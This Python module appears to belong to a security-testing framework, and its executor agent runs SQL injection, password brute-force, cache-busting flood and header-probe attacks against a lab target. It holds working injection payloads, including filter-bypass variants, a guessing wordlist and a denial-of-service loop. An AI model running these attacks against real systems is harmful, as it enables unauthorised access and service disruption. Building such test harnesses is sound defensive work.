"""Executor agent: runs the attack against the target and records every request.

No LLM is involved. Attack success is decided by inspecting the target's response, so the
result is reproducible and independent of any model's opinion.
"""

import time

import httpx

from ..schemas import AttackPlan, AttackType, AttemptResult, ExecutionResult
from ..target_facts import DDOS_BURST_SIZE, DDOS_OVERWHELM_THRESHOLD, SECRET_PRODUCT

# A fixed test suite covering several SQL injection techniques. The last two are bypass
# variants: a boolean chain with no comment marker, and the same chain obfuscated with inline
# comments. They defeat the signature WAF and the blacklist validator respectively.
SQLI_LOGIN_PAYLOADS = [
    "' OR '1'='1' --",
    "admin' --",
    "' OR 1=1 --",
    "' OR '1'='1' OR '1'='1",
    "'/**/OR/**/'1'='1'/**/OR/**/'1'='1",
]

SQLI_SEARCH_PAYLOADS = [
    "' OR '1'='1' --",
    "' OR 1=1 --",
    "' OR '1'='1' OR '1'='1",
    "'/**/OR/**/'1'='1'/**/OR/**/'1'='1",
]

WRONG_PASSWORD = "not-the-password-42"

# DDoS scenario: the report endpoint is flooded twice. The first burst repeats one query, which a
# cache can absorb; the second varies the query every time to bust the cache and still force the
# expensive work. A burst overwhelms the server when it computes more than the safe threshold.
DDOS_ENDPOINT = "/report"

# Credential-guessing scenario: a short wordlist whose last entry is the weak account's password.
BRUTE_FORCE_USERNAME = "operator"
PASSWORD_WORDLIST = [
    "123456",
    "password",
    "qwerty",
    "111111",
    "iloveyou",
    "admin",
    "welcome",
    "Password1",
]


class ExecutorAgent:
    def __init__(self, client: httpx.Client):
        self.client = client

    def run(self, plan: AttackPlan, iteration: int) -> ExecutionResult:
        started = time.perf_counter()
        if plan.attack_type == AttackType.SQL_INJECTION:
            attempts = self._sql_injection(plan.target_endpoint)
        elif plan.attack_type == AttackType.BRUTE_FORCE:
            attempts = self._brute_force()
        elif plan.attack_type == AttackType.DDOS:
            attempts = self._ddos()
        elif plan.attack_type == AttackType.PHISHING:
            attempts = self._phishing(plan.target_endpoint)
        else:
            raise NotImplementedError(f"Executor does not yet support {plan.attack_type.value}")
        return ExecutionResult(
            iteration=iteration,
            attack_type=plan.attack_type,
            target_endpoint=plan.target_endpoint,
            attempts=attempts,
            duration_s=time.perf_counter() - started,
        )

    def _sql_injection(self, endpoint: str) -> list[AttemptResult]:
        path = endpoint.split("?")[0]
        if path == "/products":
            return [self._inject_search(path, payload) for payload in SQLI_SEARCH_PAYLOADS]
        return [self._inject_login(payload) for payload in SQLI_LOGIN_PAYLOADS]

    def _inject_login(self, payload: str) -> AttemptResult:
        started = time.perf_counter()
        response = self.client.post("/login", data={"username": payload, "password": WRONG_PASSWORD})
        latency_ms = (time.perf_counter() - started) * 1000
        body = _json(response)
        authenticated = body.get("authenticated") is True
        return AttemptResult(
            payload=f"username={payload}",
            status_code=response.status_code,
            succeeded=authenticated,
            evidence=_login_evidence(authenticated, body),
            latency_ms=latency_ms,
        )

    def _brute_force(self) -> list[AttemptResult]:
        attempts: list[AttemptResult] = []
        for index, guess in enumerate(PASSWORD_WORDLIST, start=1):
            started = time.perf_counter()
            response = self.client.post(
                "/login", data={"username": BRUTE_FORCE_USERNAME, "password": guess}
            )
            latency_ms = (time.perf_counter() - started) * 1000
            body = _json(response)
            found = body.get("authenticated") is True
            attempts.append(
                AttemptResult(
                    payload=f"{BRUTE_FORCE_USERNAME}: guess #{index}",
                    status_code=response.status_code,
                    succeeded=found,
                    evidence=_brute_force_evidence(found, body),
                    latency_ms=latency_ms,
                )
            )
            if found or body.get("blocked"):
                break
        return attempts

    def _ddos(self) -> list[AttemptResult]:
        return [
            self._flood("identical flood", ["flood"] * DDOS_BURST_SIZE),
            self._flood("cache-busting flood", [f"flood-{i}" for i in range(DDOS_BURST_SIZE)]),
        ]

    def _flood(self, label: str, queries: list[str]) -> AttemptResult:
        started = time.perf_counter()
        computed = cached = throttled = 0
        last_status: int | None = None
        for query in queries:
            response = self.client.get(DDOS_ENDPOINT, params={"q": query})
            last_status = response.status_code
            body = _json(response)
            if response.status_code == 429 or body.get("blocked"):
                throttled += 1
            elif body.get("computed"):
                computed += 1
            elif body.get("cached"):
                cached += 1
        overwhelmed = computed > DDOS_OVERWHELM_THRESHOLD
        return AttemptResult(
            payload=f"{label}: {len(queries)} requests to {DDOS_ENDPOINT}",
            status_code=last_status,
            succeeded=overwhelmed,
            evidence=_ddos_evidence(overwhelmed, computed, cached, throttled),
            latency_ms=(time.perf_counter() - started) * 1000,
        )

    def _phishing(self, endpoint: str) -> list[AttemptResult]:
        """Probe the page's hardening headers. Each probe is a weakness a phishing or drive-by
        page could abuse; a weakness that is still open counts as a successful attack."""
        path = endpoint.split("?")[0] or "/"
        started = time.perf_counter()
        response = self.client.get(path)
        latency_ms = (time.perf_counter() - started) * 1000
        headers = response.headers
        csp = headers.get("content-security-policy", "")
        frameable = "x-frame-options" not in headers and "frame-ancestors" not in csp
        no_csp = "content-security-policy" not in headers
        sniffable = headers.get("x-content-type-options", "").lower() != "nosniff"
        probes = [
            ("clickjacking (framing allowed)", frameable,
             "page can be framed for a clickjacking overlay", "framing denied"),
            ("content injection (no CSP)", no_csp,
             "no Content-Security-Policy to restrict injected content", "content restricted by CSP"),
            ("MIME sniffing", sniffable,
             "MIME sniffing allowed, drive-by content can be mistyped", "MIME sniffing disabled"),
        ]
        return [
            AttemptResult(
                payload=f"GET {path}: {label}",
                status_code=response.status_code,
                succeeded=weak,
                evidence=weak_evidence if weak else safe_evidence,
                latency_ms=latency_ms,
            )
            for label, weak, weak_evidence, safe_evidence in probes
        ]

    def _inject_search(self, path: str, payload: str) -> AttemptResult:
        started = time.perf_counter()
        response = self.client.get(path, params={"q": payload})
        latency_ms = (time.perf_counter() - started) * 1000
        body = _json(response)
        leaked = SECRET_PRODUCT in body.get("products", [])
        return AttemptResult(
            payload=f"q={payload}",
            status_code=response.status_code,
            succeeded=leaked,
            evidence=_search_evidence(leaked, body),
            latency_ms=latency_ms,
        )


def _json(response: httpx.Response) -> dict:
    try:
        data = response.json()
    except ValueError:
        return {}
    return data if isinstance(data, dict) else {}


def _login_evidence(authenticated: bool, body: dict) -> str:
    if authenticated:
        return f"authentication bypassed, logged in as {body.get('user')}"
    if body.get("blocked"):
        return f"request blocked by {body['blocked']}"
    return "login rejected"


def _search_evidence(leaked: bool, body: dict) -> str:
    if leaked:
        return f"leaked hidden record {SECRET_PRODUCT}"
    if body.get("blocked"):
        return f"request blocked by {body['blocked']}"
    return "no hidden data returned"


def _brute_force_evidence(found: bool, body: dict) -> str:
    if found:
        return f"valid credentials found for {BRUTE_FORCE_USERNAME}"
    if body.get("blocked"):
        return f"request blocked by {body['blocked']}"
    return "credentials rejected"


def _ddos_evidence(overwhelmed: bool, computed: int, cached: int, throttled: int) -> str:
    detail = f"{computed} served expensively, {cached} cached, {throttled} throttled"
    if overwhelmed:
        return f"server overwhelmed: {detail}"
    return f"flood absorbed: {detail}"
